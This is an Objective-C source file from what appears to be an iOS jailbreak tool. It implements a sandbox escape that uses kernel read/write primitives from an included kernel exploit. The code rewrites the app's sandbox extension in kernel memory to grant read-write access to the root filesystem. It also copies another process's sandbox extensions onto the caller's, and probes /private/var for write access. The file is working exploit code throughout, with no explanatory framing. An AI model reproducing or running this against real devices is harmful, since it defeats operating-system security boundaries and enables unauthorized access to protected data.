//
//  sandbox.m
//  Cofi
//
//  Created by seo on 4/6/26.
//

#import <Foundation/Foundation.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <unistd.h>

#import "sandbox.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/krw.h"
#import "../kexploit/kutils.h"
#import "../kexploit/vnode.h"
#import "../kexploit/offsets.h"
#import "sandbox_structs.h"
#import "../DopamineKRW.h"
#import "../LogTextView.h"

// The original idea is from https://x.com/CrazyMind90/status/2040484080622465056
// Kudos to CrazyMind90 for revealing new sbx escape technique!
// This is almost same behavior with sandbox_extension_consume with r/w on root
// Confirmed works on iPhone 14 Pro/17.2.1, iPhone SE3/26.0

static uint64_t find_extension_set(uint64_t sbx) {
    uint64_t words[0x40] = {0};
    if (kdy_dopamine_kread(sbx, words, sizeof(words)) != sizeof(words)) return 0;
    for (int i = 0; i < 16; i++) {
        log_user("[SBX] sbx[%02d]=0x%llx\n", i, words[i]);
    }
    for (int o = 0; o < 0x40; o++) {
        uint64_t p = words[o];
        if (!is_kaddr_valid(p)) continue;
        uint64_t buckets[9] = {0};
        if (kdy_dopamine_kread(p, buckets, sizeof(buckets)) != sizeof(buckets)) continue;
        int nonzero = 0, valid = 0;
        for (int i = 0; i < 9; i++) {
            if (!buckets[i]) continue;
            nonzero++;
            if (is_kaddr_valid(buckets[i])) valid++;
        }
        if (nonzero == 0 || valid != nonzero) continue;
        BOOL looksReal = NO;
        for (int i = 0; i < 9 && !looksReal; i++) {
            uint64_t node[3] = {0};
            if (!buckets[i] || !is_kaddr_valid(buckets[i])) continue;
            if (kdy_dopamine_kread(buckets[i], node, sizeof(node)) != sizeof(node)) continue;
            if (!is_kaddr_valid(node[2])) continue;
            char cname[64] = {0};
            if (kdy_dopamine_kread(node[2], cname, sizeof(cname) - 1) != sizeof(cname) - 1) continue;
            if (strncmp(cname, "com.apple.", 10) == 0) looksReal = YES;
        }
        if (looksReal) {
            log_user("[SBX] ext_set candidate off=0x%x p=0x%llx buckets=%d\n", o * 8, p, nonzero);
            return p;
        }
    }
    return 0;
}

int patch_sandbox_ext(void) {
    uint64_t self = kdy_jb_proc_find(getpid());
    if (!self) self = proc_self();
    uint64_t label = proc_get_cred_label(self);
    uint64_t sbx = label_get_sandbox(label);
    log_user("[SBX] self=0x%llx label=0x%llx sbx=0x%llx\n", self, label, sbx);
    if (!sbx || !is_kaddr_valid(sbx))
        return -1;

    uint64_t ext_set_kptr = find_extension_set(sbx);
    log_user("[SBX] ext_set=0x%llx\n", ext_set_kptr);
    if (!ext_set_kptr || !is_kaddr_valid(ext_set_kptr))
        return -1;

    struct extension_set ext_set = {0};
    kreadbuf(ext_set_kptr, &ext_set, sizeof(struct extension_set));

    for (int i = 0; i < 9; i++) {
        uint64_t node_kptr = (uint64_t)ext_set.type_buckets[i];
        int nodes = 0;
        while (node_kptr && is_kaddr_valid(node_kptr) && nodes++ < 512) {
            struct extension_class_node ext_class_node = {0};
            kreadbuf(node_kptr, &ext_class_node, sizeof(ext_class_node));

            char name[256] = {0};
            uint64_t name_ptr = (uint64_t)ext_class_node.class_name;
            if (name_ptr && is_kaddr_valid(name_ptr))
                kreadbuf(name_ptr, name, 255);

            log_user("[SBX] bucket=%d node=0x%llx name=%s\n", i, node_kptr, name);
            if (strstr(name, "com.apple.sandbox.container") != NULL ||
                strstr(name, "com.apple.app-sandbox.read") != NULL) {
                uint64_t ext_kptr = (uint64_t)ext_class_node.ext_list_head;
                if (!ext_kptr || !is_kaddr_valid(ext_kptr)) {
                    node_kptr = (uint64_t)ext_class_node.next;
                    continue;
                }

                struct extension ext = {0};
                kreadbuf(ext_kptr, &ext, sizeof(ext));
                uint64_t path_buf = (uint64_t)ext.data_ptr;
                if (!path_buf || !is_kaddr_valid(path_buf)) {
                    node_kptr = (uint64_t)ext_class_node.next;
                    continue;
                }

                uint8_t root_path[] = { '/', '\0' };
                kwritebuf(path_buf, root_path, 2);

                const char *new_class = "com.apple.app-sandbox.read-write";
                kwritebuf(path_buf + 2, (void *)new_class, strlen(new_class) + 1);

                uint8_t cn_buf[0x20];
                kreadbuf(node_kptr, cn_buf, 0x20);
                *(uint64_t *)(cn_buf + offsetof(struct extension_class_node, class_name)) = path_buf + 2;
                kwritebuf(node_kptr, cn_buf, sizeof(struct extension_class_node));

                kwrite64(ext_kptr + offsetof(struct extension, path_len), 1);
                kwrite8(ext_kptr + offsetof(struct extension, file.consumed), 1);
                kwrite8(ext_kptr + offsetof(struct extension, file.storage_class), SC_ISSUED);

                struct stat st;
                stat("/", &st);
                kwrite32(ext_kptr + offsetof(struct extension, file.st_dev), (uint32_t)st.st_dev);
                kwrite64(ext_kptr + offsetof(struct extension, st_ino), (uint64_t)st.st_ino);

                kwrite64(ext_set_kptr + offsetof(struct extension_set, type_buckets[0]), node_kptr);

                if (check_sandbox_var_rw() == -1)
                    return -1;
                return 0;
            }

            node_kptr = (uint64_t)ext_class_node.next;
        }
    }

    return -1;
}

int check_sandbox_var_rw(void) {
    const char *probe = "/private/var/mobile/.cofi_sbx_probe";
    int fd = open(probe, O_CREAT | O_RDWR, 0600);
    if (fd >= 0) {
        close(fd);
        unlink(probe);
        return 0;
    }
    pid_t pid = getpid();
    int r = sandbox_check(pid, "file-read-data",  SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, "/private/var");
    int w = sandbox_check(pid, "file-write-data", SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, "/private/var");
    return (r == 0 && w == 0) ? 0 : -1;
}

int borrow_sandbox_ext(const char* process) {
    if (!process) return -1;

    uint64_t victim_proc = proc_find_by_name(process);
    if (!victim_proc || victim_proc == (uint64_t)-1 || !is_kaddr_valid(victim_proc)) {
        printf("borrow_sandbox_ext: process not found: %s proc=0x%llx\n",
               process, victim_proc);
        return -1;
    }

    uint64_t self_label = proc_get_cred_label(proc_self());
    if (!self_label || !is_kaddr_valid(self_label)) {
        printf("borrow_sandbox_ext: invalid self label=0x%llx\n", self_label);
        return -1;
    }
    uint64_t self_sbx = label_get_sandbox(self_label);
    if (!self_sbx || !is_kaddr_valid(self_sbx)) {
        printf("borrow_sandbox_ext: invalid self sandbox=0x%llx\n", self_sbx);
        return -1;
    }
    
    struct sandbox_label self_sbx_lbl = {0};
    kreadbuf(self_sbx, &self_sbx_lbl, sizeof(struct sandbox_label));
    uint64_t self_ext_set_kptr = (uint64_t)self_sbx_lbl.extension_set;
    printf("self_sbx_lbl->ext_set = 0x%llx\n", self_ext_set_kptr);
    if (!self_ext_set_kptr || !is_kaddr_valid(self_ext_set_kptr)) {
        printf("borrow_sandbox_ext: invalid self extension set=0x%llx\n", self_ext_set_kptr);
        return -1;
    }

    uint64_t victim_label = proc_get_cred_label(victim_proc);
    if (!victim_label || !is_kaddr_valid(victim_label)) {
        printf("borrow_sandbox_ext: invalid victim label for %s label=0x%llx\n",
               process, victim_label);
        return -1;
    }
    uint64_t victim_sbx = label_get_sandbox(victim_label);
    if (!victim_sbx || !is_kaddr_valid(victim_sbx)) {
        printf("borrow_sandbox_ext: invalid victim sandbox for %s sandbox=0x%llx\n",
               process, victim_sbx);
        return -1;
    }
    
    struct sandbox_label victim_sbx_lbl = {0};
    kreadbuf(victim_sbx, &victim_sbx_lbl, sizeof(struct sandbox_label));
    uint64_t victim_ext_set_kptr = (uint64_t)victim_sbx_lbl.extension_set;
    printf("victim_sbx_lbl->ext_set = 0x%llx\n", victim_ext_set_kptr);
    if (!victim_ext_set_kptr || !is_kaddr_valid(victim_ext_set_kptr)) {
        printf("borrow_sandbox_ext: invalid victim extension set for %s ext=0x%llx\n",
               process, victim_ext_set_kptr);
        return -1;
    }
    
    
    struct extension_set self_ext_set = {0};
    kreadbuf(self_ext_set_kptr, &self_ext_set, sizeof(struct extension_set));
    struct extension_set victim_ext_set = {0};
    kreadbuf(victim_ext_set_kptr, &victim_ext_set, sizeof(struct extension_set));
    
    for(int i = 0; i < 9; i++) {
        uint64_t what = kread64(victim_ext_set_kptr + offsetof(struct extension_set, type_buckets[i]));
        kwrite64(self_ext_set_kptr + offsetof(struct extension_set, type_buckets[i]), what);
    }
    
    return 0;
}
